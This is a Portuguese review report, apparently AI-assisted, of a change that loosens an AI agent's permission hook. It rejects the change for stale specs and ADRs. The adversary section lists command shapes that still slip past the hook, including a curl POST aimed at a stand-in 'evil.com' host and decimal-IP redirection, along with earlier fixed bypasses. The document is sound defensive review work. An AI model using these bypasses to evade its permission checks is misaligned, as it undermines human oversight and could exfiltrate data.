# Revisão independente

Rodadas anteriores: `evidence/independent-review-1.md` e `evidence/independent-review-2.md`.

## Security

Modelo: gemini-4-neon-high; conversation_id: c9599387-e623-43ba-85a9-642a73976590

Rodada 2: os cinco achados da rodada 1 foram corrigidos e nenhum achado novo foi provado. A segurança não viu as correções das rodadas 2 e 3, revistas pelo adversário e pelos testes.

## Adversário

Modelo: gemini-4-neon-high; conversation_id: e2f39b77-d89d-4f12-9026-c753b3a188fc

Rodada 3: achados A e B da rodada 2 corrigidos. Nenhum achado provado dentro do modelo de ameaça.

Ressalvas corrigidas depois da rodada 3, com teste: a string do `-c` de um executor perdia exclusão e force push quando havia `-p`; `pnpm dlx --shell-mode "vercel --prod"` passava.

Ressalvas que ficam: `uvx --preview poetry export` é negado (flag fora da lista); `pnpm dlx -C packages/gh eslint .` pede; `dart pub --verbosity all publish` passa; `curl -X POST http://localhost/a ">" evil.com` e IP decimal antes de `>` passam (comando montado de propósito).

## QA

### Gates

`aifw validate --change ask-only-what-matters --write --json`, rodado uma vez com o código deste worktree (`PYTHONPATH`): build, cli-docs, context-integrity, lint, manifest, project-map, secret-scan, session-conformance, tests (`pytest -q -n auto`) e typecheck passam; `missingArtifacts` vazio. O único bloqueio foi `independent-review`, esperado sem a linha final. Registro em `evidence/validation.json`.

### Critérios e cenários

Testes em `tests_python/`; `T` é `test_ask_only_what_matters.py`.

| Cenário ou critério | Evidência | Situação |
| --- | --- | --- |
| SCN-HOOK-CODE-NETWORK | `T::test_network_names_in_code_run`, `..._in_a_script_file_run`, `test_network_in_code_and_localhost_keep_their_limits`, `test_other_actions_in_the_same_code_keep_their_rule` | coberto |
| SCN-HOOK-DISPOSABLE-WORK | `T::test_writes_to_localhost_run`, `test_writes_that_may_leave_the_machine_ask`, `test_a_lease_push_to_a_work_branch_runs`, `test_other_forced_pushes_ask` | coberto |
| SCN-HOOK-ASK-DELETE-INSTALL | `test_hooks.py::test_only_deleting_the_project_and_forced_pushes_ask`, `T::test_installs_run_unless_the_policy_asks`, `test_deleting_*` | coberto |
| SCN-HOOK-HARD-CORE-DENY, PS-READS, QUIET-CONTROL | `test_hooks.py` (docstrings com o id), `test_approved_scope.py`, `T::test_the_fixed_core_is_still_denied` | coberto |
| SCN-HOOK-COMMIT-BESIDE-REMOTE | `T::test_a_commit_beside_other_commands`, `test_a_commit_beside_a_default_branch_push_asks_for_the_push` | coberto |
| SCN-SUBAGENTS-DEFINITIONS-CONTROL | `test_reviewer_guardrails.py::test_subagent_files_no_longer_ask`, `T::test_deleting_files_runs` (`rm .claude/agents/aifw-qa.md`) | coberto |
| Aceitação 1: cenários do delta passam | gate `tests`; `evidence/tests.txt` (2457 passed) | coberto |
| Aceitação 2: só ficam mais livres os casos do Scope | `evidence/compare-main.txt` | coberto; o script da comparação não foi gravado (ressalva) |

### Textos em vigor

Termos procurados (`git grep` no projeto, fora de `changes/`, testes e referência gerada): instalar/install/`trustedPackages`/`git clone` com pedir/confirmar; arquivo do AIFW, excluir/delete, `deletes_aifw`, `AIFW_TEXT`, `AIFW_FILE`, `AIFW_PARENTS`; commit misto, negado, chamada própria; force push, `--force-with-lease`, localhost, `opaqueCode`, nome de rede; `uv tool`; ADR-0025, 0030, 0034, 0037, 0056, 0072, 0078, 0081, 0083, 0090.

Trechos que a mudança tornou falsos e que o diff não atualiza (defeitos provados):

1. `.aifw/specs/current/claude-hook.yaml:240` (SCN-HOOK-GITBASH-PATHS): "o segundo pede confirmação pela instalação que o script faz". Instalar não pede mais; um script com `subprocess.run(["pip","install","requests"])` dá `allow` em `aifw hook explain` neste repositório. O próprio diff trocou o fixture e o esperado desse teste (`test_structure_leftovers.py::test_a_script_in_gitbash_tmp_is_read`). O requisito não está no delta, então continua falso depois do archive.
2. `.aifw/specs/current/agent-autonomy.yaml:39` (REQ-AUTONOMY-BRANCH-PUSH): "force push ... devem pedir". `git push --force-with-lease origin feat/x` dá `allow`. Fora do delta.
3. `.aifw/specs/current/agent-autonomy.yaml:75` (REQ-AUTONOMY-EXTERNAL-WRITES): escrever fora da allowlist "deve pedir". Escrita em localhost e rede em código passam (`T::test_writes_to_localhost_run`, `test_network_names_in_code_run`). Fora do delta.
4. `docs/decisions/ADR-0081-local-auto-update.md:10` (aceito): "O hook pede confirmação para `uv tool ...` dentro das sessões, regra mantida a pedido da pessoa". `aifw hook explain --command 'uv tool install --force .'` dá `allow`. ADR-0081 não está em "Altera" do ADR-0090 nem tem nota no status.
5. ADRs aceitos contraditos sem emenda no ponto: `ADR-0037:21` (force push pede) e `ADR-0056:21` (continuam pedindo: force push), falsos para `--force-with-lease` (a nota de status do ADR-0056 cita só exclusão e instalação); `ADR-0034:93` (scripts que enviam dados pedem como o comando direto), falso para rede em código com `opaqueCode: allow`. ADR-0037 e ADR-0034 não estão em "Altera".

Para fechar: operações `modified` nos deltas de `claude-hook` (REQ-HOOK-GITBASH-PATHS) e de `agent-autonomy` (os dois requisitos, com delta novo), e nota de status nos ADR-0034, 0037, 0056 e 0081, com eles em "Altera" do ADR-0090.

Ressalvas (não reprovam):

- `docs/security.md:5` resume "escrita em serviço fora da allowlist pede confirmação", sem as exceções novas.
- `ADR-0072:27` (apagar arquivo do AIFW continua pedindo), `ADR-0077:29` (exclusão de arquivo do AIFW) e `ADR-0049:12` (confirmação de instalar) citam o comportamento antigo.
- `docs/migrations.md:87` diz que instalações sempre pedem; é passo de versão lançada, corrigido pela seção nova.
- Entradas não lançadas antigas do CHANGELOG (ADR-0056, 0072, 0078) descrevem o comportamento anterior; a entrada nova declara que as altera.
- O delta de REQ-HOOK-ASK-DELETE-INSTALL ainda lista "assinatura" entre o que pede, o que já contradizia REQ-AUTONOMY-NO-SIGNED-COMMIT antes desta mudança.
- `change.yaml`: o `summary` é mais estreito que o Scope (não cita instalar pacote em geral nem excluir arquivo do AIFW; cita só "ruff pelo uvx"). `approval.md` traz só "sim" e o `proposal.md` foi commitado depois; não dá para conferir daqui qual plano foi aprovado.

Atualizados: ADR-0090, CHANGELOG (com "Atenção ao atualizar"), `docs/migrations.md`, README, `docs/claude-code.md`, skill `aifw-workflow`, schema e `.aifw/permissions.yaml`.

### Standards

Fontes: `AGENTS.md`, convenções de ADR, delta e CHANGELOG, `ruff` (gate `lint` passa); não há `CONTRIBUTING.md` nem `CODING_STANDARDS.md`. Nenhuma violação dura de padrão de código. Questões de juízo:

- Possível Duplicated Code: `RUNNER_SUBCOMMANDS` em `shell.py` repete o que `INSTALL` já sabe (`npm exec`, `pnpm dlx`, `yarn dlx`, `bun x`, `pipx run`, `uv tool`).
- Possível Primitive Obsession: `runner_commands` devolve lista que mistura listas de palavras e strings de shell, separadas por `isinstance`.
- Possível Mysterious Name: `deletes_root` também decide sobre `.aifw` e `.claude` da home.

Resultado: reprovado
